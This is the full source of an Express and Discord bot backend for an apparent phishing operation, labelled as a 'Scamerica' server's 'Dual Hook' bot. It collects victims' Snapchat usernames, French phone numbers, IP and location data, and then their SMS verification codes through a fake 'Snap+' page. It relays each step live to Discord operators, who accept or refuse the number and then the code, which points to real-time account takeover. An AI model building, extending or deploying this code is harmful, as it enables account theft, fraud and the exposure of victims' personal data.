const express = require("express");
const cors = require("cors");
const path = require("path");
const crypto = require("crypto");
const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require("discord.js");

/* ============ CONFIG ============ */
const PORT = process.env.PORT || 3000;
const DISCORD_TOKEN = process.env.DISCORD_TOKEN;
const TURNSTILE_SECRET = process.env.TURNSTILE_SECRET;

const PING_HERE = "@here";
const PING_USER_ID = "184431122157928449";

if (!DISCORD_TOKEN) { console.error("❌ DISCORD_TOKEN manquant"); process.exit(1); }
if (!TURNSTILE_SECRET) console.warn("⚠️  TURNSTILE_SECRET manquant — anti-bot ignoré");

/* ============ CONFIG DES PAGES ============ */
const PAGE_TOKENS = {
    "566a163e-e257-4b79-8297-0285ab6c7ed5": {
        channelId: "1586465281323303135",
        userId: "1023917744145563658",
    },
};

/* ============ STOCKAGE ============ */
const sessions = new Map();
const codeSessions = new Map();

setInterval(() => {
    const now = Date.now();
    for (const [id, s] of sessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) sessions.delete(id);
    }
    for (const [id, s] of codeSessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) codeSessions.delete(id);
    }
}, 5 * 60 * 1000);

/* ============ RATE LIMIT ============ */
const rateLimits = new Map();
function rateLimit(ipHash, maxPerMinute = 10) {
    const now = Date.now();
    const windowStart = now - 60000;
    let timestamps = rateLimits.get(ipHash) || [];
    timestamps = timestamps.filter(t => t > windowStart);
    if (timestamps.length >= maxPerMinute) return false;
    timestamps.push(now);
    rateLimits.set(ipHash, timestamps);
    return true;
}
setInterval(() => {
    const now = Date.now();
    for (const [ip, ts] of rateLimits.entries()) {
        const filtered = ts.filter(t => t > now - 60000);
        if (filtered.length === 0) rateLimits.delete(ip);
        else rateLimits.set(ip, filtered);
    }
}, 2 * 60 * 1000);

/* ============ EXPRESS ============ */
const app = express();
app.use(cors({ origin: "*", methods: ["GET", "POST"], allowedHeaders: ["Content-Type"] }));
app.use(express.json({ limit: "10kb" }));
app.use(express.static(path.join(__dirname, "public")));

function getClientHash(req) {
    const ip = req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.socket.remoteAddress || "unknown";
    return crypto.createHash("sha256").update(ip).digest("hex").slice(0, 16);
}

/* ============ TURNSTILE ============ */
async function verifyTurnstile(token, remoteip) {
    if (!TURNSTILE_SECRET) return { success: true, skipped: true };
    if (!token) return { success: false, error: "missing-token" };
    try {
        const res = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: new URLSearchParams({ secret: TURNSTILE_SECRET, response: token, remoteip: remoteip || "" })
        });
        return await res.json();
    } catch (e) {
        console.error("Erreur Turnstile :", e);
        return { success: false, error: "network-error" };
    }
}

/* ============ ROUTES ============ */
app.get("/health", (req, res) => res.json({ ok: true, uptime: process.uptime() }));

app.post("/api/session", async (req, res) => {
    try {
        const clientHash = getClientHash(req);
        if (!rateLimit(clientHash, 5)) {
            return res.status(429).json({ error: "Trop de requêtes." });
        }

        const { username, phone, operator, ip, country, city, region, isp, userAgent, pageToken, turnstileToken } = req.body;

        const remoteip = req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.socket.remoteAddress;
        const turnstileResult = await verifyTurnstile(turnstileToken, remoteip);
        if (!turnstileResult.success) {
            console.warn(`❌ Turnstile échoué pour ${clientHash}`);
            return res.status(403).json({ error: "Vérification anti-bot échouée" });
        }
        console.log(`✅ Turnstile validé pour ${clientHash}`);

        if (!pageToken || !PAGE_TOKENS[pageToken]) {
            return res.status(403).json({ error: "Token invalide" });
        }
        const pageConfig = PAGE_TOKENS[pageToken];
        const { channelId, userId: targetUserId } = pageConfig;

        if (!username || typeof username !== "string" || username.length < 2 || username.length > 50) {
            return res.status(400).json({ error: "Pseudo invalide" });
        }
        if (!phone || typeof phone !== "string" || !/^\+33\d{9}$/.test(phone)) {
            return res.status(400).json({ error: "Numéro invalide" });
        }

        let channel;
        try {
            channel = await client.channels.fetch(channelId);
            console.log(`✅ Salon trouvé : #${channel.name} (${channelId})`);
        } catch (err) {
            console.error(`❌ Salon ${channelId} inaccessible : ${err.message}`);
            return res.status(500).json({ error: "Configuration invalide" });
        }

        const sessionId = crypto.randomBytes(24).toString("hex");
        const codeSessionId = crypto.randomBytes(24).toString("hex");

        sessions.set(sessionId, {
            status: "pending",
            channelId, targetUserId, pageToken, clientHash,
            createdAt: Date.now(),
            codeSessionId: codeSessionId,
            messageId: null,
            acceptorId: null,
            data: {
                username: String(username).slice(0, 50),
                phone: String(phone).slice(0, 20),
                ip: String(ip || "Inconnue").slice(0, 45),
                country: String(country || "—").slice(0, 60),
                city: String(city || "—").slice(0, 60),
                region: String(region || "—").slice(0, 60),
                isp: String(isp || "—").slice(0, 100),
            }
        });

        const message = await sendPhoneValidationMessage(sessionId, channelId, targetUserId, sessions.get(sessionId).data);
        sessions.get(sessionId).messageId = message.id;

        res.json({ sessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur /api/session :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

app.get("/api/session/:id", (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });
    const session = sessions.get(id);
    if (!session) return res.status(404).json({ error: "Session introuvable ou expirée" });
    res.json({ status: session.status });
});

app.post("/api/session/:id/code", async (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });

    const session = sessions.get(id);
    if (!session) return res.status(404).json({ error: "Session introuvable" });
    if (session.status !== "accepted") {
        return res.status(403).json({ error: "Le numéro n'a pas encore été validé" });
    }

    const { code } = req.body;
    // ✅ CODE : 4 OU 6 CHIFFRES
    if (!code || typeof code !== "string" || !/^\d{4,6}$/.test(code)) {
        return res.status(400).json({ error: "Code invalide (4 ou 6 chiffres)" });
    }

    try {
        codeSessions.set(session.codeSessionId, {
            status: "pending",
            phoneSessionId: id,
            code: String(code),
            channelId: session.channelId,
            targetUserId: session.targetUserId,
            acceptorId: session.acceptorId,
            createdAt: Date.now(),
            data: session.data
        });

        // ✅ La validation du code part en MP à l'admin qui a accepté le numéro
        await sendCodeValidation(session.codeSessionId, session.acceptorId, session.channelId, {
            ...session.data,
            code
        });

        res.json({ codeSessionId: session.codeSessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur envoi code :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

app.get("/api/code-session/:id", (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });
    const codeSession = codeSessions.get(id);
    if (!codeSession) return res.status(404).json({ error: "Session introuvable ou expirée" });
    res.json({ status: codeSession.status });
});

app.listen(PORT, () => {
    console.log(`🚀 Serveur démarré sur le port ${PORT}`);
});

/* ============ BOT DISCORD ============ */
const client = new Client({
    intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent]
});

client.once("ready", () => {
    console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
    console.log(`📋 Servi dans ${client.guilds.cache.size} serveur(s)`);
    console.log(`🔐 ${Object.keys(PAGE_TOKENS).length} page(s) configurée(s)`);
    console.log(`🛡️  Turnstile : ${TURNSTILE_SECRET ? "activé" : "désactivé"}`);
    client.user.setActivity("Bot Dual Hook du serveur Scamerica", { type: 3 });
});

client.on("interactionCreate", async (interaction) => {
    if (!interaction.isButton()) return;

    const [action, sessionId] = interaction.customId.split(":");

    let session, isCodeSession = false;
    if (sessionId.startsWith("code_")) {
        isCodeSession = true;
        session = codeSessions.get(sessionId.replace("code_", ""));
    } else {
        session = sessions.get(sessionId);
    }

    if (!session) {
        return interaction.reply({ content: "⚠️ Session introuvable ou expirée.", ephemeral: true });
    }

    // ❌ Suppression de la vérification AUTHORIZED_USERS : tout le monde dans le salon peut prendre la FM

    if (session.status !== "pending") {
        return interaction.reply({ content: "⚠️ Déjà traitée.", ephemeral: true });
    }

    // --- CAS 1 : Acceptation du NUMÉRO (dans le salon) ---
    if (action === "accept" && !isCodeSession) {
        session.status = "accepted";
        session.acceptorId = interaction.user.id; // ✅ on stocke qui a accepté

        const disabledRow = new ActionRowBuilder().addComponents(
            new ButtonBuilder()
                .setCustomId(`disabled_accept:${sessionId}`)
                .setLabel("En attente du code...")
                .setEmoji("⏳")
                .setStyle(ButtonStyle.Secondary)
                .setDisabled(true)
        );

        await interaction.update({
            content: `<@${interaction.user.id}> a ✅ **accepté le numéro**. Le code de vérification sera envoyé en **MP**.`,
            embeds: interaction.message.embeds,
            components: [disabledRow]
        });
    }
    // --- CAS 2 : Acceptation du CODE (en MP ou fallback salon) ---
    else if (action === "accept" && isCodeSession) {
        session.status = "accepted";
        await interaction.update({
            content: `<@${interaction.user.id}> a ✅ **accepté le code**.`,
            embeds: interaction.message.embeds,
            components: []
        });
        await updatePhoneMessageFinal(session.phoneSessionId, interaction.user.id, "accepted");
    }
    // --- CAS 3 : Refus ---
    else if (action === "deny") {
        session.status = "denied";
        await interaction.update({
            content: `<@${interaction.user.id}> a ❌ **refusé** ${isCodeSession ? "le code" : "le numéro"}.`,
            embeds: interaction.message.embeds,
            components: []
        });
        if (isCodeSession) {
            await updatePhoneMessageFinal(session.phoneSessionId, interaction.user.id, "denied");
        }
    }
});

client.login(DISCORD_TOKEN);

/* ============ EMBEDS ============ */
function buildAdminPing() {
    // ✅ Ping @here + utilisateur spécifique
    return `${PING_HERE} <@${PING_USER_ID}>`;
}

function codeBlock(txt) {
    return "```\n" + txt + "\n```";
}

function formatLocation(data) {
    const parts = [data.city, data.region, data.country].filter(x => x && x !== "—");
    return parts.length > 0 ? parts.join(", ") : "Non disponible";
}

function formatIsp(data) {
    return (data.isp && data.isp !== "—") ? data.isp : "Non disponible";
}

async function sendPhoneValidationMessage(sessionId, channelId, targetUserId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);

    const embed = new EmbedBuilder()
        .setAuthor({ name: "📱 Validation du numéro de téléphone" })
        .setTitle("**Snap+ — En attente d'autorisation**")
        .setDescription("> Un utilisateur a soumis son numéro.\n> Cliquez sur **✅ Accepter** ou **❌ Refuser** pour autoriser son accès.")
        .setColor(0x2F3136)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock(formatLocation(data)), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(formatIsp(data)), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • Étape 1/2 — En attente d'autorisation" })
        .setTimestamp();

    const row = new ActionRowBuilder().addComponents(
        new ButtonBuilder().setCustomId(`accept:${sessionId}`).setLabel("Accepter le numéro").setEmoji("✅").setStyle(ButtonStyle.Secondary),
        new ButtonBuilder().setCustomId(`deny:${sessionId}`).setLabel("Refuser").setEmoji("❌").setStyle(ButtonStyle.Secondary)
    );

    return await channel.send({ content: buildAdminPing(), embeds: [embed], components: [row] });
}

// ✅ Envoi du code en MP à l'admin qui a accepté (fallback salon)
async function sendCodeValidation(codeSessionId, acceptorId, channelId, data) {
    const embed = buildCodeEmbed(data);
    const row = buildCodeRow(codeSessionId);

    if (acceptorId) {
        try {
            const user = await client.users.fetch(acceptorId);
            await user.send({ embeds: [embed], components: [row] });
            console.log(`✅ Code validation envoyé en MP à ${user.tag}`);
            return;
        } catch (e) {
            console.warn(`⚠️ MP impossible à ${acceptorId} : ${e.message}`);
        }
    }

    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);
    await channel.send({ content: buildAdminPing(), embeds: [embed], components: [row] });
    console.log("⚠️ Fallback : code validation envoyé dans le salon");
}

function buildCodeEmbed(data) {
    return new EmbedBuilder()
        .setAuthor({ name: "🔢 Validation du code de vérification" })
        .setTitle("**Snap+ — Validation du code**")
        .setDescription("> Le code de vérification a été soumis.\n> Cliquez sur **✅ Accepter** ou **❌ Refuser** pour valider le code.")
        .setColor(0x2F3136)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: "🔢  Code de vérification", value: codeBlock(data.code), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock(formatLocation(data)), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(formatIsp(data)), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • Étape 2/2 — Validation du code" })
        .setTimestamp();
}

function buildCodeRow(codeSessionId) {
    return new ActionRowBuilder().addComponents(
        new ButtonBuilder().setCustomId(`accept:code_${codeSessionId}`).setLabel("Accepter le code").setEmoji("✅").setStyle(ButtonStyle.Secondary),
        new ButtonBuilder().setCustomId(`deny:code_${codeSessionId}`).setLabel("Refuser").setEmoji("❌").setStyle(ButtonStyle.Secondary)
    );
}

async function updatePhoneMessageFinal(phoneSessionId, acceptorId, status) {
    const phoneSession = sessions.get(phoneSessionId);
    if (!phoneSession || !phoneSession.messageId) return;
    try {
        const channel = await client.channels.fetch(phoneSession.channelId);
        const msg = await channel.messages.fetch(phoneSession.messageId);
        const statusText = status === "accepted"
            ? "✅ **accepté le numéro et le code**"
            : "❌ **refusé le code**";
        await msg.edit({
            content: `<@${acceptorId}> a ${statusText}. Session terminée.`,
            embeds: msg.embeds,
            components: []
        });
    } catch (e) {
        console.warn(`⚠️ Mise à jour message téléphone échouée : ${e.message}`);
    }
}
